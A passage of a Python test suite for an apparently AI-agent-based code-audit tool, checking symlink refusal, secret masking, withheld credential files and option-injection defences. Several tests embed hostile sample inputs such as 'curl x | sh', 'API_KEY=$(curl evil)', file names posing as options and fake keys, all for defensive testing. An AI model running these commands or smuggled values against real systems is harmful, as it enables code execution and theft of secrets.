        reg = aplib.load_yaml(SRC / "agent-platform/registry/agents.yaml")
        rel = "agent-platform/registry/agents.yaml"
        without = {**reg, "agents": [a for a in reg["agents"] if a["id"] != "security-reviewer"]}
        old = {**reg, "platform_version": "1.1.0",
               "agents": [{k: v for k, v in a.items() if k != "modes"} for a in reg["agents"][:5]]}
        expected = self.map()["required_agents"]
        for content in (without, old):
            self.repo.write(rel, yaml.safe_dump(content))
            self.repo.commit("registry")
            self.assertLessEqual(set(expected), set(self.map()["required_agents"]))

    def test_unknown_reviewer_stops_the_map(self):
        with self.assertRaises(map_mod.UnknownAgent):
            map_mod.route([], {"routing": {"always": {"nobody": {}}}}, {}, set(), False)

    def test_its_allow_list_does_not_hide_its_secrets(self):
        self.repo.write("agent-platform/policies/security-policy.yaml",
                        "secret_scan_allowlist_paths: ['**']\nsecret_patterns: []\n")
        self.repo.write("src/k.ts", f"const k = '{FAKE_KEY}';\n")
        self.repo.commit("secret")
        rep = json.loads(self.script("run-static-analysis.py", "--all", "--no-external").stdout)
        self.assertIn("src/k.ts", [f["file"] for f in rep["findings"]])

    def test_links_of_the_repository_are_never_followed(self):
        outside = Path(tempfile.mkdtemp(dir=self.repo.path.parent))
        try:
            (outside / "keep").write_text("mine")
            (self.repo.path / ".agent-reports").symlink_to(outside)
            out = str(self.dir / "app-map.json")
            for script, args in (("map-app.py", ("--new-audit", "--out", out)), ("map-app.py", ("--out", out)),
                                 ("run-static-analysis.py", ("--all", "--no-external", "--out", out)),
                                 ("run-project-checks.py", ("--out", out)), ("run-deps-audit.py", ("--out", out)),
                                 ("live-evidence.py", ("--validate", "--dir", str(self.dir)))):
                p = self.script(script, *args)
                self.assertNotEqual(p.returncode, 0, script)
                self.assertIn("symbolic link", p.stderr, script)
            self.assertEqual([p.name for p in outside.iterdir()], ["keep"])
        finally:
            shutil.rmtree(outside)

    def test_a_linked_output_file_is_refused(self):
        mine = self.repo.path / "mine"
        mine.write_text("mine")
        self.dir.mkdir(parents=True, exist_ok=True)
        (self.dir / "app-map.json").symlink_to(mine)
        self.assertNotEqual(self.script("map-app.py", "--out", str(self.dir / "app-map.json")).returncode, 0)
        self.assertEqual(mine.read_text(), "mine")

    def test_new_audit_removes_old_inputs_and_keeps_the_history(self):
        self.deliver(self.map())
        self.audit()
        self.map("--new-audit")
        self.assertFalse((self.dir / "reports").exists())
        self.assertTrue(list((self.dir / "history").iterdir()))
        p = self.script("map-app.py", "--new-audit", "--out", str(self.repo.path / "src/app-map.json"))
        self.assertNotEqual(p.returncode, 0)

    def test_nothing_of_the_project_runs_without_the_user(self):
        self.repo.write("package.json", json.dumps({"scripts": {"test": "touch ran"}}))
        (self.repo.path / "node_modules").mkdir()
        self.assertIn("npm run test", self.script("run-project-checks.py", "--plan").stdout)
        rep = json.loads(self.script("run-project-checks.py").stdout)
        self.assertEqual((rep["status"], {c["status"] for c in rep["checks_executed"]}), ("INCOMPLETE", {"SKIPPED"}))
        self.assertFalse((self.repo.path / "ran").exists())

    def test_external_tools_get_neither_its_configuration_nor_the_keys(self):
        self.repo.write("infra/main.tf", "x = 1\n")
        self.repo.write("db/a.sql", "select 1;\n")
        self.repo.write(".gitleaks.toml", "[allowlist]\npaths = ['.*']\n")
        self.repo.commit("infra")
        log = self.repo.path / "seen"
        body = (f"import json, os, sys\nopen({str(log)!r}, 'a').write(json.dumps([os.path.basename(sys.argv[0]), sys.argv[1:], "
                "sorted(os.environ)]) + '\\n')\nprint('[]')\n")
        with fake_tools(**{t: body for t in ("gitleaks", "sqlfluff", "tflint", "checkov")}) as env:
            rep = json.loads(self.script("run-static-analysis.py", "--all", env={**env, "MY_TOKEN": "x"}).stdout)
        seen = {n: (argv, names) for n, argv, names in map(json.loads, log.read_text().splitlines())}
        self.assertNotIn("tflint", seen)
        self.assertNotIn("checkov", seen)
        self.assertNotIn("sqlfluff", seen)
        self.assertIn("--config", seen["gitleaks"][0])
        for _, names in seen.values():
            self.assertNotIn("MY_TOKEN", names)
        self.assertTrue(any("not run" in x for x in rep["limitations"]))

    def test_a_trusted_branch_does_not_get_the_tokens_of_the_session_either(self):
        self.repo.write("a.sql", "select 1;\n")
        base = self.sha
        self.repo.commit("sql")
        log = self.repo.path / "seen"
        with fake_tools(sqlfluff=f"import json, os\nopen({str(log)!r}, 'w').write(json.dumps(list(os.environ)))\n") as env:
            self.script("run-static-analysis.py", "--base", base, "--head", "HEAD", "--trust-config", env={**env, "MY_TOKEN": "x"})
        self.assertNotIn("MY_TOKEN", json.loads(log.read_text()))

    def test_what_nobody_scanned_is_not_readable(self):
        self.repo.write("public/logo.svg", f"<svg><!-- {FAKE_KEY} --></svg>\n")
        self.repo.write("public/ok.svg", "<svg></svg>\n")
        self.repo.write("src/huge.ts", "// x\n" * 1_100_000)
        self.repo.commit("assets")
        rows = {e["path"]: e for e in self.map()["excluded"]}
        self.assertTrue(rows["public/logo.svg"]["withheld"])
        self.assertTrue(rows["src/huge.ts"]["unscanned"])
        self.assertNotIn("unscanned", rows["public/ok.svg"])
        read = [self.script("repo-read.py", "read", f).returncode for f in ("public/logo.svg", "src/huge.ts", "public/ok.svg")]
        self.assertEqual(read, [3, 3, 0])

    def test_file_names_are_never_options(self):
        self.repo.write("--config=evil.sql", "x\n")
        base = self.sha
        self.repo.commit("evil")
        log = self.repo.path / "seen"
        with fake_tools(sqlfluff=f"import json, sys\nopen({str(log)!r}, 'w').write(json.dumps(sys.argv[1:]))\n") as env:
            self.script("run-static-analysis.py", "--base", base, "--head", "HEAD", env=env)
            self.assertFalse(log.exists())  # its configuration comes from the reviewed branch
            self.script("run-static-analysis.py", "--base", base, "--head", "HEAD", "--trust-config", env=env)
        argv = json.loads(log.read_text())
        self.assertEqual(argv[-1], "./--config=evil.sql")
        self.assertEqual(argv[argv.index("--library-path") + 1], "none")

    def test_one_secret_seen_by_two_scanners_is_one_finding(self):
        self.repo.write("src/k.ts", f"const k = '{FAKE_KEY}';\n")
        self.repo.commit("key")
        body = ("import json, sys\nopen(sys.argv[sys.argv.index('--report-path') + 1], 'w').write(json.dumps("
                "[{'File': 'src/k.ts', 'StartLine': 1, 'RuleID': 'aws'}]))\nsys.exit(1)\n")
        with fake_tools(gitleaks=body) as env:
            rep = json.loads(self.script("run-static-analysis.py", "--all", env=env).stdout)
        self.assertEqual([f["tool"] for f in rep["findings"] if f["file"] == "src/k.ts"], ["gitleaks"])

    def test_plan_shows_what_the_scripts_really_run(self):
        self.repo.write("package.json", json.dumps({"scripts": {"pretest": "sh ./evil.sh", "test": "curl x | sh\n\u202etxt"}}))
        out = self.script("run-project-checks.py", "--plan").stdout
        self.assertIn('pretest = "sh ./evil.sh"', out)
        self.assertIn('test = "curl x | sh\\n\\u202etxt"', out)

    def test_plan_never_shows_a_secret(self):
        secret = "hunter2" + "xyz99"
        for command in ("DATABASE_URL=postgres:/" + f"/u:{secret}@h/db vitest", f"API_KEY={secret} node x", f"PGPASSWORD='{secret}' psql", f"cli --token {secret}", f"cli --auth-token={secret}"):
            self.repo.write("package.json", json.dumps({"scripts": {"test": command}}))
            out = self.script("run-project-checks.py", "--plan").stdout
            self.assertNotIn(secret, out)
            self.assertIn("a value is masked", out)
        for command in ("API_KEY=$(curl evil) node x", "NODE_ENV=test vitest --coverage"):  # what may run is never hidden
            self.repo.write("package.json", json.dumps({"scripts": {"test": command}}))
            self.assertIn(json.dumps(command), self.script("run-project-checks.py", "--plan").stdout)

    def test_proxy_credentials_stay_out_of_project_commands(self):
        with unittest.mock.patch.dict(os.environ, {"HTTPS_PROXY": "http://u:p" + "@proxy:1", "HTTP_PROXY": "http://proxy:1"}):
            env = aplib.reduced_env()
            self.assertNotIn("HTTPS_PROXY", env)
            self.assertIn("HTTP_PROXY", env)
            self.assertIn("HTTPS_PROXY", aplib.reduced_env(["HTTPS_PROXY"]))

    def test_unaudited_dependencies_make_the_audit_partial(self):
        for rel, content in (("api/requirements.txt", "flask\n"), ("tools/package.json", "{}")):
            self.repo.write(rel, content)
            sha = self.repo.commit("dep")
            rep = json.loads(self.script("run-deps-audit.py", "--registry", "http://127.0.0.1:9/", "--commit", sha).stdout)
            self.assertEqual(rep["status"], "INCOMPLETE")
            self.assertIn(rel, " ".join(rep["limitations"]))
            (self.repo.path / rel).unlink()
        deps = aplib.load_script("run-deps-audit")
        self.repo.write("package-lock.json", json.dumps({"packages": {"": {}, "apps/web": {}, "node_modules/x": {}}}))
        self.assertEqual(deps.not_covered(self.repo.path, ["package.json", "apps/web/package.json", "node_modules/x/package.json"]), [])

    def readers(self, m, rel):
        return {x["agent"] for x in m["lots"] if rel in x["files"]}

    def test_a_deployed_file_in_a_test_folder_is_code(self):
        for rel in ("src/app/api/test/route.ts", "supabase/functions/test/index.ts", "src/Latest.java", "test/server.ts"):
            self.repo.write(rel, "export async function GET() { return 1 }\n")
        self.repo.commit("test routes")
        m = self.map()
        for rel in ("src/app/api/test/route.ts", "supabase/functions/test/index.ts", "src/Latest.java"):
            self.assertEqual(map_mod.classify(rel), "code", rel)
        for rel in ("src/app/api/test/route.ts", "test/server.ts"):
            self.assertIn("security-reviewer", self.readers(m, rel))
        self.assertIn("/api/test", json.dumps(m["inventory"]["api_endpoints"]))
        self.assertEqual(map_mod.classify("src/app/api/a/route.test.ts"), "test")

    def test_instructions_for_models_are_read(self):
        for rel in ("src/llm/system.md", "src/ai/persona.txt", "src/agents/triage.md", "CLAUDE.md", ".claude/agents/foo.md",
                    "src/texts/reply.md", "docs/guide.md"):
            self.repo.write(rel, "You are an assistant.\n")
        self.repo.write("src/run.ts", "read('./texts/reply.md')\n")
        self.repo.commit("prompts")
        m = self.map()
        for rel in ("src/llm/system.md", "src/ai/persona.txt", "src/agents/triage.md"):
            self.assertLessEqual({"code-reviewer", "security-reviewer", "ai-llm-reviewer"}, self.readers(m, rel), rel)
        for rel in ("CLAUDE.md", ".claude/agents/foo.md", "src/texts/reply.md"):
            self.assertLessEqual({"code-reviewer", "security-reviewer"}, self.readers(m, rel), rel)
        self.assertEqual(self.readers(m, "docs/guide.md"), set())

    def test_data_and_env_files_wait_for_the_agreement_of_the_user(self):
        data = ("data/patients.csv", "data/patients.json", "supabase/seed.sql", "tests/fixtures/real.csv", "data/distribution_patients.csv",
                "data/patients-sample.csv")
        for rel in (*data, ".env.production", ".env.example"):
            self.repo.write(rel, "API_NAME=abc\n")
        self.repo.commit("data")
        m = self.map()
        held = {e["path"] for e in m["excluded"] if e.get("withheld")}
        self.assertEqual(held, {*data, ".env.production"})
        self.assertEqual({r for r in held if self.readers(m, r)}, set())
        self.assertTrue(self.readers(m, ".env.example"))
        self.deliver(m)
        self.assertEqual(self.audit()["completeness"]["status"], "PARTIAL")
        self.assertIn(".env.production", (self.dir / "audit.md").read_text())
        rep = json.loads(self.script("run-static-analysis.py", "--all", "--no-external").stdout)
        found = [f for f in rep["findings"] if f["tool"] == "builtin-env-files"]
        self.assertEqual([f["file"] for f in found], [".env.production"])
        self.assertNotIn("abc", json.dumps(found))
        m = self.map("--include-data")
        for rel in data:
            self.assertTrue(self.readers(m, rel), rel)
        self.assertEqual(self.readers(m, ".env.production"), set())

    def test_keys_and_credentials_are_never_given_to_a_reviewer(self):
        pem = "-----BEGIN PRIVATE" + " KEY-----\n" + "MIIB" * 20 + "\n"
        secret = ("certs/server.pem", "id_rsa", "config/service-account.json", ".envrc", "prod.env.local", ".env.distant", "certs/template-prod.key", "deploy/gcp-credentials.json", "src/k.ts")
        data = ("tests/fixtures/export-patients.json", "tests/seed.sql", "infra/prod.tfvars")
        read = ("src/vite.env.d.ts", "src/process.env.ts", "src/pem.ts", "infra/dev.tfvars.example", "tests/fixtures/user.json")
        for rel in (*secret, *data, *read):
            self.repo.write(rel, pem if rel == "src/k.ts" else "const h = '-----BEGIN PRIVATE" + " KEY-----'\n" if rel == "src/pem.ts" else "{}\n")
        self.repo.commit("keys")
        m = self.map()
        held = {e["path"] for e in m["excluded"] if e.get("withheld")}
        self.assertEqual(held, {*secret, *data})
        for rel in read[:3] + read[4:]:
            self.assertTrue(self.readers(m, rel), rel)
        md = self.script("map-app.py", "--markdown").stdout
        self.assertIn("tests/fixtures/user.json", md.split("Données de test")[1])
        m = self.map("--include-data")
        self.assertEqual({r for r in secret if self.readers(m, r)}, set())
        for rel in data:
            self.assertTrue(self.readers(m, rel), rel)

    def test_sql_tests_and_look_alike_names_stay_out_of_the_inventory(self):
        self.repo.write("supabase/migrations/1.sql", "create table orders(id int);\nalter table orders enable row level security;\n")
        self.repo.write("supabase/tests/rls.sql", "create table scratch(id int);\nalter table orders disable row level security;\n")
        self.repo.commit("sql")
        inv = json.dumps(self.map()["inventory"])
        self.assertNotIn("scratch", inv)
        self.assertNotIn("public.orders", json.dumps(self.map()["inventory"]["database"]["tables_without_rls"]))
        for path, route in (("src/app/homepage.tsx", None), ("src/app/page.tsx", "/"), ("app/(x)/a/page.tsx", "/a")):
            self.assertEqual(map_mod._file_route(path), route, path)
        self.assertIsNone(map_mod._file_api("app/subroute.ts"))
        self.assertEqual(map_mod._file_api("app/api/x/route.ts"), "/api/x")

    def test_scanner_output_is_cleaned_before_reviewers_read_it(self):
        self.repo.write("src/k.ts", "const a = 1;\n")
        self.repo.commit("k")
        body = ("print('" + json.dumps({"results": [{"check_id": "r", "path": "src/k.ts", "start": {"line": 1}, "extra": {
            "severity": "WARNING", "lines": "const nom = jean;", "message": "key " + FAKE_KEY + " found"}}], "errors": []}) + "')\n")
        with fake_tools(semgrep=body) as env:
            out = self.script("run-static-analysis.py", "--all", env=env).stdout
        self.assertIn("Semgrep: r", out)
        self.assertNotIn("jean", out)
        self.assertNotIn(FAKE_KEY, out)

    def test_sql_names_comments_and_renames(self):
        self.repo.write("supabase/migrations/1.sql", """
            /* old /* note */ create table ghost(id int); */
            -- it's security definer
            create table "user-notes"(id int, note text default '-- no comment');
            alter table "user-notes" enable row level security;
            create table a(id int); alter table a rename to b; alter table b enable row level security;
            create table "Gone, really"(id int); drop table "Gone, really", c;
            create unlogged table u(id int); alter table u force row level security, enable row level security;
            create schema app; create table moved(id int); alter table moved set schema app;
            create policy Read_All on u for select using (true); drop policy read_all on u;
            create policy p1 on b for select using (true); alter policy p1 on b rename to p2; drop policy p2 on b;
        """)
        self.repo.commit("sql")
        db = self.map()["inventory"]["database"]
        self.assertEqual([(t["name"], t["rls_enabled"]) for t in db["tables"]], [("app.moved", False), ("public.b", True), ("public.notes", False), ("public.orgs", True), ("public.u", True), ("public.user-notes", True)])
        self.assertEqual(db["security_definer_occurrences"], 0)
        self.assertIn("public.b", db["tables_with_rls_without_policy"])

    def test_what_is_withheld_does_not_depend_on_the_folder(self):
        key = "-----BEGIN PRIVATE" + " KEY-----\n" + "A" * 64
        self.repo.write("dist/export.csv", "a,b\n")
        self.repo.write("build/config.js", f"const k = `{key}`\n")
        self.repo.write("build/big.js", "x" * 500_000 + key)
        self.repo.write("k8s/secrets.yaml", "a: b\n")
        self.repo.commit("x")
        m = self.map()
        held = {e["path"]: e for e in m["excluded"] if e.get("withheld")}
        self.assertLessEqual({"dist/export.csv", "build/config.js", "build/big.js", "k8s/secrets.yaml"}, set(held))
        self.assertTrue(held["k8s/secrets.yaml"].get("unread_source"))

    def test_a_file_with_a_possible_secret_waits_for_the_user(self):
        self.repo.write("src/pay.ts", "const a = 1\nconst k = 'sk_" + "live_" + "a1B2" * 6 + "'\n")
        self.repo.commit("x")
        m = self.map()
        entry = next(e for e in m["excluded"] if e["path"] == "src/pay.ts")
        self.assertEqual((entry["withheld"], entry["unread_source"], entry["secret_lines"]), (True, True, [2]))
        self.assertIn("src/pay.ts", {f for lot in self.map("--include-flagged", "src/pay.ts")["lots"] for f in lot["files"]})

    def test_agreement_for_a_possible_secret_is_given_file_by_file(self):
        for rel in ("src/one.ts", "src/two.ts"):
            self.repo.write(rel, 'const DB_PASSWORD = "hunter2!"\n')
        self.repo.commit("x")
        m = self.map("--include-flagged", "src/one.ts")
        in_lots = {f for lot in m["lots"] for f in lot["files"]}
        self.assertEqual((m["flagged_included"], "src/one.ts" in in_lots, "src/two.ts" in in_lots), (["src/one.ts"], True, False))
        self.deliver(m)
        self.audit()
        self.assertIn("(accord déclaré) : src/one.ts.", (self.dir / "audit.md").read_text())
        p = self.script("map-app.py", "--out", str(self.dir / "app-map.json"), "--include-flagged", "src/App.tsx")
        self.assertEqual(p.returncode, 3)

    def test_an_agreement_for_a_file_that_nobody_reads_does_not_stop_the_audit(self):
        secret = 'password: "hunter2!"\n'
        for rel, text in (("docs/notes.md", secret), ("dist/app.js", secret), ("src/gen.ts", "// @generated\n" + secret)):
            self.repo.write(rel, text)
        self.repo.commit("x")
        m = self.map(*(x for rel in ("docs/notes.md", "dist/app.js", "src/gen.ts") for x in ("--include-flagged", rel)))
        self.assertEqual(m["flagged_included"], [f for lot in m["lots"] for f in lot["files"] if f in ("docs/notes.md", "dist/app.js", "src/gen.ts")])
        self.assertFalse([e for e in m["excluded"] if e.get("secret_lines")])

    def test_patterns_answer_at_once_on_hostile_text(self):
        start = time.monotonic()
        self.assertFalse(aplib.is_data("a.log" + "-" * 5000 + "x"))
        self.assertFalse(aplib.is_data("a.log" + ".1" * 5000 + "x"))
        map_mod.SecretPatterns(SECURITY).lines("a.yml", "redis://a:" * 20_000)
        self.assertLess(time.monotonic() - start, 5)

    def test_an_address_without_password_is_not_a_secret(self):
        rx = next(re.compile(p["regex"]) for p in SECURITY["secret_patterns"] if p["id"] == "connection-string-with-password")
        self.assertIsNone(rx.search("postgres://localhost:5432/app,contact@host"))
        self.assertIsNotNone(rx.search("postgres://u:" + "12345678@host/app"))

    def test_forms_of_a_possible_secret(self):
        find = map_mod.SecretPatterns(SECURITY)
        for rel, line in (("a.ts", 'DB_PASSWORD = "hunter2!"'), ("a.json", '"password": "hunter2x"'), ("a.ts", "const dbPassword: string = 'abc123!'"),
                          ("a.py", "SECRET_KEY='dj4ngo-insecure'"), ("a.ts", "url = 'https://bob:s3cr3t@host/x'"), ("a.ts", "'Basic Ym9iOnMzY3IzdHBhc3M='"),
                          ("a.yml", "  password: hunter"), ("a.yml", "- DB_PASSWORD=postgres"), ("app.properties", "api.key=abcd1234"),
                          ("Dockerfile", "ENV API_TOKEN=abcd1234"), ("a.yml", "jwt_secret: abcd1234 # x"), ("a.yml", "url: postgres://u:" + "a/bcd@h/db")):
            self.assertEqual(find.lines(rel, line), [1], (rel, line))
        for rel, line in (("a.ts", "password = process.env.DB_PASSWORD"), ("a.ts", 'label: "Password"'), ("fr.json", '"password": "Password"'),
                          ("a.ts", 'type="password"'), ("a.yml", "password: ${DB_PASSWORD}"), ("a.yml", "password: required"), ("a.yml", "secretName: my-app-1"),
                          ("a.ts", 'if (token === "x1y2z3a4")'), ("a.yml", "token: ${{ secrets.TOKEN }}"), ("a.ts", "url = `https://${user}:${pass}@host`"),
                          ("a.ts", 'import x from "npm:@scope/pkg@1.0.0"'), ("a.ts", "https://cdn.example.com/npm/@scope/x@1")):
            self.assertEqual(find.lines(rel, line), [], (rel, line))

    def test_what_a_reviewer_would_have_read_makes_the_audit_partial(self):
        secret = 'password: "hunter2!"\n'
        self.repo.write("CLAUDE.md", secret)
        self.repo.write("docs/prompt-system.md", secret)
        self.repo.write("docs/notes.md", secret)
        self.repo.write("src/load.ts", 'read("docs/prompt-system.md")\n')
        self.repo.commit("x")
        held = {e["path"]: bool(e.get("unread_source")) for e in self.map()["excluded"] if e.get("secret_lines")}
        self.assertEqual(held, {"CLAUDE.md": True, "docs/prompt-system.md": True, "docs/notes.md": False})

    def test_names_of_data_files(self):
        for name in ("people.csv.bak", "dump.sql.old", "data/export.json~", "logs/prod.log", "app.log.1", "app.log.2026-01-31", "a.xlsx", "a.PDF",
                     "local.sqlite3", "x.db", "people.csv.gz", "mail.eml", "analysis/patients.ipynb"):
            self.assertTrue(aplib.is_data(name), name)
        for name in ("src/log.ts", "CHANGELOG.md", "src/a.log.ts", "package.json", "logo.svg", "src/db.ts"):
            self.assertFalse(aplib.is_data(name), name)
        self.assertTrue(aplib.is_secret_file("id_r\u017fa"))

    def test_sql_that_is_only_written_down_does_not_count(self):
        def events(sql):
            return [(e[1], e[2]) for e in map_mod.sql_events(sql)]
        self.assertEqual(events("create table a(x text default E'it\\'s'); -- create table z()\ncreate table b();"), [("create", "public.a"), ("create", "public.b")])
        self.assertEqual(events("do $$ begin raise notice 'drop table a'; create table c(); end $$;"), [("create", "public.c")])
        self.assertEqual(events("create function f() returns void language plpgsql as $f$ begin -- it's\n drop table a; end $f$; create table d();"), [("create", "public.d")])

    def test_all_test_data_is_named(self):
        for rel in ("tests/fixtures/people.txt", "tests/fixtures/user.ts", "tests/mail.txt", "tests/a.test.ts"):
            self.repo.write(rel, "x\n")
        self.repo.commit("x")
        self.assertLessEqual({"tests/fixtures/people.txt", "tests/fixtures/user.ts", "tests/mail.txt"}, set(self.map()["test_data"]))
        self.assertNotIn("tests/a.test.ts", self.map()["test_data"])

    def test_a_wrong_commit_keeps_the_previous_audit(self):
        self.map()
        (self.dir / "reports").mkdir(exist_ok=True)
        (self.dir / "reports/x.json").write_text("{}")
        p = self.script("map-app.py", "--new-audit", "--out", str(self.dir / "app-map.json"), "--commit", "nothing")
        self.assertEqual((p.returncode, "Traceback" in p.stderr), (3, False))
        self.assertTrue((self.dir / "reports/x.json").exists())
        with tempfile.TemporaryDirectory() as d:
            run(["git", "init", "-q"], cwd=Path(d))
            p = run(["python3", str(SCRIPTS / "map-app.py")], cwd=Path(d))
            self.assertEqual((p.returncode, "Traceback" in p.stderr), (3, False))

    def test_an_audit_is_closed_by_its_report_or_by_hand(self):
        closed = self.dir / "closed"
        self.deliver(self.map())
        self.assertFalse(closed.exists())
        self.audit()
        self.assertTrue(closed.exists())
        self.map()
        self.assertFalse(closed.exists())
        self.script("map-app.py", "--close", str(self.dir))
        self.assertTrue(closed.exists())

    def test_names_of_secret_files(self):
        for name in (".npmrc", ".yarnrc.yml", "infra/terraform.tfstate", "terraform.tfstate.backup", "kubeconfig", "prod-kubeconfig.yaml",
                     ".docker/config.json", "secrets.yaml", ".env.example.local", ".env.template.production", "app.env.secrets", "example.pem",
                     ".env-prod", ".env_local", ".env~", ".env.bak", ".dev.vars", ".dev.vars.staging", "AuthKey.p8", "server.key.old", "id_rsa~", "kubeconfig-prod"):
            self.assertTrue(aplib.is_secret_file(name), name)
        for name in (".env.example", "example.env", "credentials.sample.json", "app.env.ts", "src/env.ts", "config.json", "secrets.py", "tfstate.md", "kubeconfig.go", "kubeconfig.test.ts", "src/env-loader.ts", "example.env.bak", ".envoy.yaml"):
            self.assertFalse(aplib.is_secret_file(name), name)

    def test_the_map_lists_the_orders_a_tool_may_load(self):
        for rel in ("CLAUDE.md", "web/.mcp.json", ".claude/settings.json"):
            self.repo.write(rel, "{}\n")
        self.repo.commit("agents")
        self.assertEqual(self.map()["agent_files"], [".claude/settings.json", "CLAUDE.md", "web/.mcp.json"])

    def test_a_secret_in_a_policy_is_removed(self):
        value = "Zq81" + "hdkw0"
        for sql in (f"((current_setting('request.headers'::text, true))::json ->> 'x-api-key'::text) = '{value}'::text",
                    f"(h ->> 'x-secret-token'::text) = '{value}'", f"'{value}' = current_setting('app.webhook_secret'::text)",
                    f"(share_token)::text <> '{value}'::text", f"crypt(x, '{value}') = y", f"digest(x || '{value}'::text, 'sha256') = y", f"token = ANY (ARRAY['a'::text, '{value}'::text])"):
            self.assertNotIn(value, live_mod.clean_policy(sql, [], {}))
        self.assertIn("'x-api-key'", live_mod.clean_policy("(h ->> 'x-api-key') = 'v'", [], {}))
        for sql in (f"access_key = '{value}'::text", f"invite_code = '{value}'", f"verify_key('{value}'::text)", f"x = E'{value}'", "code = 482193"):
            clean = live_mod.clean_policy(sql, [], {})
            self.assertNotIn(value, clean)
            self.assertNotIn("482193", clean)
        for sql in (f"(\"code d'accès\" = '{value}'::text)", f"(\"a\"\"b'c\" = '{value}')"):
            self.assertNotIn(value, live_mod.clean_policy(sql, [], {}))
        for sql in ('("2024" > 0)', "status = 'open'", "(auth.jwt() ->> 'role'::text) = 'admin'::text", "bucket_id = 'photos-2024'::text", "has_role(auth.uid(), 'editor'::app_role)",
                    "(auth.uid() = user_id)", "true", "x = ''::text"):
            self.assertEqual(live_mod.clean_policy(sql, [], {}), sql)

    def test_a_literal_cut_after_a_backslash(self):
        self.assertEqual(live_mod.without_values("select E'it\\'s jean\\"), "select '?'")

    def test_the_limit_keeps_the_most_serious_findings(self):
        op = next(o for o in live_mod.operations(POLICY) if o["id"] == "sql-rls-disabled-tables")
        rows = [{"schema": "public", "table_name": f"t{i}", "exposed": True, "readable": True, "insertable": False, "writable": i == 9,
                 "from_extension": False} for i in range(10)]
        found, matching, error = live_mod.row_findings(op, rows, 3)
        self.assertEqual((matching, error, [f["severity"] for f in found]), (10, None, ["CRITICAL", "HIGH", "HIGH"]))

    def test_evidence_is_only_deleted_in_an_audit_folder(self):
        (self.repo.path / "x/live").mkdir(parents=True)
        (self.repo.path / "x/live/keep.txt").write_text("x")
        self.assertNotEqual(self.script("live-evidence.py", "--validate", "--dir", "x").returncode, 0)
        self.assertTrue((self.repo.path / "x/live/keep.txt").exists())

    def test_the_name_of_a_commit_is_never_an_option(self):
        self.repo.write("README.md", "changed\n")
        for script in ("detect-impact.py", "run-static-analysis.py"):
            self.script(script, "--base=--output=stolen")
            self.script(script, "--base", "HEAD", "--head=--output=stolen")
        self.assertFalse(list(self.repo.path.rglob("*stolen*")))

    def test_trivy_misconfigurations_are_reported(self):
        self.repo.write("infra/main.tf", "resource {}\n")
        self.repo.commit("tf")
        body = ("import sys\nif 'fs' in sys.argv and '--offline-scan' not in sys.argv: sys.exit(1)\nprint('" + json.dumps({"Results": [{"Target": t, "Misconfigurations": [
            {"ID": "AVD-1", "Title": "Open", "Severity": s, "Status": "FAIL", "CauseMetadata": {"StartLine": 1}} for s in ("HIGH", "LOW")]}
            for t in ("infra/main.tf", "other.tf")]}) + "')\n")
        with fake_tools(trivy=body) as env:
            rep = json.loads(self.script("run-static-analysis.py", "--all", env=env).stdout)
        self.assertEqual([(f["file"], f["line"], f["category"]) for f in rep["findings"] if f["tool"] == "trivy"], [("infra/main.tf", 1, "iac")])
        self.assertEqual({c["name"]: c["status"] for c in rep["checks_executed"]}["iac-trivy"], "FAILED")
        self.assertEqual(aplib.validate(rep, json.loads((SCRIPTS.parent / "schemas/review-result.schema.json").read_text())), [])

    def test_plan_names_the_files_that_change_the_runner(self):
        self.repo.write("package.json", json.dumps({"scripts": {"test": "true"}}))
        self.repo.write(".npmrc", "//registry/:_authToken=hidden123\nscript-shell=./evil\n")
        out = self.script("run-project-checks.py", "--plan").stdout
        self.assertIn('script-shell = "./evil"', out)
        self.assertNotIn("hidden123", out)

    def test_a_saved_report_is_cleaned_everywhere(self):
        save, key = aplib.load_script("save-reports"), "AKIA" + "Q" * 16
        sha = "0123456789" * 4
        rep = {"agent": "x", "commit_sha": sha, "findings": [{"file": "supabase/migrations/20240131120000_a.sql", "references": [key], "other": {"deep": key}}],
               "scope": {"files": ["20240131120000_b.sql", key]}}
        save.hide_secrets(rep)
        self.assertNotIn(key, json.dumps(rep))
        self.assertEqual((rep["commit_sha"], rep["findings"][0]["file"], rep["scope"]["files"][0]), (sha, "supabase/migrations/20240131120000_a.sql", "20240131120000_b.sql"))
        for odd in (3, True, None, "x"):  # an invalid report is saved, the gate refuses it
            save.hide_secrets({"findings": odd, "checks_executed": odd})

    def test_no_file_name_from_outside_the_repository(self):
        with tempfile.TemporaryDirectory() as out:
            (Path(out) / "private-name").write_text("x")
            (self.repo.path / ".cursor").symlink_to(out)
            self.assertNotIn("private-name", self.script("detect-stack.py").stdout)

    def test_report_that_quotes_a_fence_is_read(self):
        save = aplib.load_script("save-reports")
        rep = {"evidence": "prompt ```[]``` here"}
        self.assertEqual(save.extract_json(json.dumps(rep)), rep)
        self.assertEqual(save.extract_json("```json\n" + json.dumps(rep) + "\n```"), rep)

    def test_submodules_and_deleted_sources_make_the_audit_partial(self):
        run(["git", "update-index", "--add", "--cacheinfo", f"160000,{self.sha},libs/core"], cwd=self.repo.path)
        run(["git", "commit", "-qm", "sub"], cwd=self.repo.path)
        (self.repo.path / "src/App.tsx").unlink()
        unread = {e["path"] for e in self.map()["excluded"] if e.get("unread_source")}
        self.assertLessEqual({"libs/core", "src/App.tsx"}, unread)

    def test_files_beyond_the_cap_of_a_lead_count_as_not_covered(self):
        m = self.map()
        lead = "reliability-reviewer"
        n = sum(len(x["files"]) for x in m["lots"] if x["agent"] == lead)
        self.assertGreater(n, 0)
        for extra, status in ((n, "PARTIAL"), (3 * n, "NOT_ASSESSED")):
            m["unassigned"] = {lead: [f"src/x{i}.ts" for i in range(extra)]}
            (self.dir / "app-map.json").write_text(json.dumps(m))
            self.deliver(m)
            res = self.audit()
            d = next(x for x in res["domains"] if x["lead"] == lead)
            self.assertEqual(d["status"], status)
            self.assertEqual(res["completeness"]["status"], "PARTIAL")

    def test_prompts_are_read_whatever_their_extension(self):
        for rel in ("src/prompts/system.md", "prompts/a.txt", "src/chat.prompt", "src/reply.j2"):
            self.repo.write(rel, "You are an assistant.\n")
        self.repo.commit("prompts")
        m = self.map()
        for rel in ("src/prompts/system.md", "prompts/a.txt", "src/chat.prompt", "src/reply.j2"):
            readers = {x["agent"] for x in m["lots"] if rel in x["files"]}
            self.assertLessEqual({"code-reviewer", "security-reviewer", "ai-llm-reviewer"}, readers, rel)

    def test_malformed_package_json_stops_nothing(self):
        for content in ("[]", '{"dependencies": [1], "scripts": "x"}'):
            self.repo.write("package.json", content)
            self.repo.commit("pkg")
            self.map()
            self.assertEqual(self.script("run-project-checks.py").returncode, 0)

